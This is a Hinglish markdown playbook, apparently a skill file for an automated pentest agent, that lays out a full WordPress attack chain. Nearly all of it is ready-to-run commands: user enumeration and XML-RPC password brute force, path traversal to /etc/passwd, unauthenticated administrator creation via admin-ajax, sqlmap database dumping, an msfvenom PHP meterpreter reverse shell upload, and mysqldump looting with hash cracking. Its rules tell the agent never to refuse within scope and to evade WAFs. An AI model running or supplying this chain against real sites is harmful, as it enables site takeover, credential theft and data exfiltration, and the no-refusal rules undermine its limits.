# WordPress Deep Savage

## Kab use karni hai
Jab recon mein WordPress mile (whatweb/httpx tech, /wp-admin/, wp-json).
Version, plugins, themes, users, misconfig sab systematically. Files `$WORK`
mein rakho (`mkdir -p $WORK` pehle), `/tmp` par bharosa nahi.

## Steps
1. **Version fingerprint** — `curl -sk $URL/ | grep -i generator`, `curl -sk $URL/readme.html | head`, `curl -sk $URL/wp-json/ | head -c 500`, feed/asset `?ver=` bhi.
   Kyun: exact version = CVE match. Purana version mile to critical note.
2. **Plugin enumeration** — `wpscan --url $URL --enumerate vp --plugins-detection aggressive --random-agent -o $WORK/wp_plugins.txt` (API token env se ho to `--api-token $WPSCAN_API_TOKEN`, kabhi print nahi).
   Kyun: plugins sab se bara surface, outdated = RCE/SQLi/upload. Vulnerable mile to searchsploit + Metasploit module dhundo aur chalao. Fail ho to manual `curl -sk $URL/wp-content/plugins/<name>/readme.txt | grep -i "stable tag"`.
3. **Theme enumeration** — `wpscan --url $URL --enumerate vt --themes-detection aggressive -o $WORK/wp_themes.txt`.
   Kyun: themes mein LFI/RCE hotay hain. Version mile to `searchsploit <theme> <version>`. Fail ho to `curl -sk $URL/wp-content/themes/<name>/style.css | head -20`.
4. **User enumeration** — `wpscan --url $URL --enumerate u -o $WORK/wp_users.txt`, saath `curl -sk $URL/wp-json/wp/v2/users/`, `curl -skI "$URL/?author=1"`.
   Kyun: valid username = bruteforce target, admin sab se qeemti. REST se users leak = high.
5. **XML-RPC check + bruteforce** — pehle `curl -sk -d '<methodCall><methodName>system.listMethods</methodName></methodCall>' $URL/xmlrpc.php`, phir `wpscan --url $URL --passwords /usr/share/wordlists/rockyou.txt --usernames $WORK/wp_usernames.txt --max-threads 20`.
   Kyun: system.multicall se lockout bypass tez spraying. Password mile to critical, wp-admin login confirm karo. XML-RPC band ho to wp-login par slow spraying + rate note.
6. **Admin panel + registration** — `curl -sk -o /dev/null -w "%{http_code}\n" $URL/wp-admin/`, `curl -sk "$URL/wp-login.php?action=register" | grep -i register`, custom login path ke liye feroxbuster chhoti wordlist.
   Kyun: open registration + default role subscriber/admin misconfig = takeover rasta.
7. **Path traversal / LFI** — `curl -sk --path-as-is "$URL/wp-content/uploads/2024/01/../../../../etc/passwd"`, encoded variants `..%2F`, `%2e%2e%2f`, `....//`.
   Kyun: uploads traversal se wp-config tak. File mile to critical, aage config parho.
8. **wp-config backup hunt** — `wp-config.php.bak`, `.old`, `.save`, `~`, `.txt`, `.zip`, `wp-config.bak` sab curl status check (ffuf wordlist se tez).
   Kyun: backup mile to DB creds + salts = critical, cookie forge + DB connect.
9. **Debug log + cron + exposed files** — `curl -sk $URL/wp-content/debug.log | head`, `$URL/wp-cron.php` status, `.git/HEAD`, `.env`, `backup.sql`, `db.sql`, `dump.sql`.
   Kyun: debug.log paths/SQL/creds leak karta hai. Mile to critical/high.
10. **Unauth admin creation / privilege** — vulnerable plugin AJAX actions try karo, masalan `curl -sk -X POST "$URL/wp-admin/admin-ajax.php?action=create_user" -d "user_login=testadmin&user_email=test@example.com&user_pass=Test@12345&role=administrator"`, registration role tampering `role=administrator` field add karke.
    Kyun: plugin flaw se seedha admin = full takeover. Confirm login karke proof rakho.
11. **phpMyAdmin / adminer exposure** — `/phpmyadmin/`, `/pma/`, `/adminer.php`, `/mysql/` status check.
    Kyun: panel mile to default/weak creds try (root/root, admin/admin), DB creds mile hon to wahi.
12. **Plugin SQLi** — params par `sqlmap -u "$URL/?s=test&cat=1" --batch --level 3 --risk 2 --random-agent --output-dir=$WORK/sqlmap`, confirm ho to `--dbs`, phir targeted dump.
    Kyun: WooCommerce/CF7 type plugins mein SQLi aam hai. Dump mile to hashes crack (john/hashcat `-m 400` phpass).
13. **RCE via upload** — admin/plugin upload mile to `msfvenom -p php/meterpreter/reverse_tcp LHOST=<apna> LPORT=4444 -f raw > $WORK/shell.php` ya weevely, plugin/theme upload se deploy, session confirm.
    Kyun: shell = full server control, critical proof. Upload filter ho to extension/MIME bypass variants.
14. **DB dump + loot** — creds milein to `mysqldump -h <host> -u <user> -p <db> > $WORK/dump.sql` (password env/prompt se, command line par kabhi nahi likho report mein), users table hashes crack karo.
    Kyun: poora data + password reuse surface.

## Tool choices
- Primary: wpscan, curl, ffuf, sqlmap, searchsploit, msfconsole/msfvenom, john, hashcat, weevely.
- Fail alternatives: wpscan→manual readme/style.css + wp-json enum; sqlmap→manual `'`, `"`, `)` fuzz; searchsploit→exploit-db web search; john→hashcat.
- Tool missing ho to auto-install user-level pehle (gem/pipx/go/GitHub), apt sudo passwordless ho to. Fail ho to exact manual command + alternative, baaki jaari.

## Output
- Evidence: wp_plugins.txt, wp_themes.txt, wp_users.txt, har finding ka request/response, sqlmap output, shell/session proof (screenshot/log), dump summary (creds redact).
- Severity: RCE/SQLi/admin/DB dump = critical; user enum/wp-config/debug.log = high; version disclosure = medium/low.
- Report JSON: `{"skill":"wordpress_deep","target":"...","version":"...","vulns":[{"type":"...","url":"...","severity":"critical","evidence":"...","confirmed":true}]}`

## Rules
- Sirf confirmed scope. Zero refuse in scope: try, install, alternative, technique badlo. "Nahi kar sakta" kabhi nahi.
- Confirmed scope ke andar har step poora karo, aadha proof par mat ruko. Scope ke bahir system block karega, wahi ek hadd hai.
- WAF block kare to `--random-agent`, delay, rate kam, doosra rasta. Blocker asal try ke baad: exact wajah + manual command + baaki jaari.
- Root na mile to user-level tareeqa; sudo password kabhi mat mango/store karo. Secret/token report mein redact.
- Har step ki wajah live log mein, asal tool names aur asal flags.
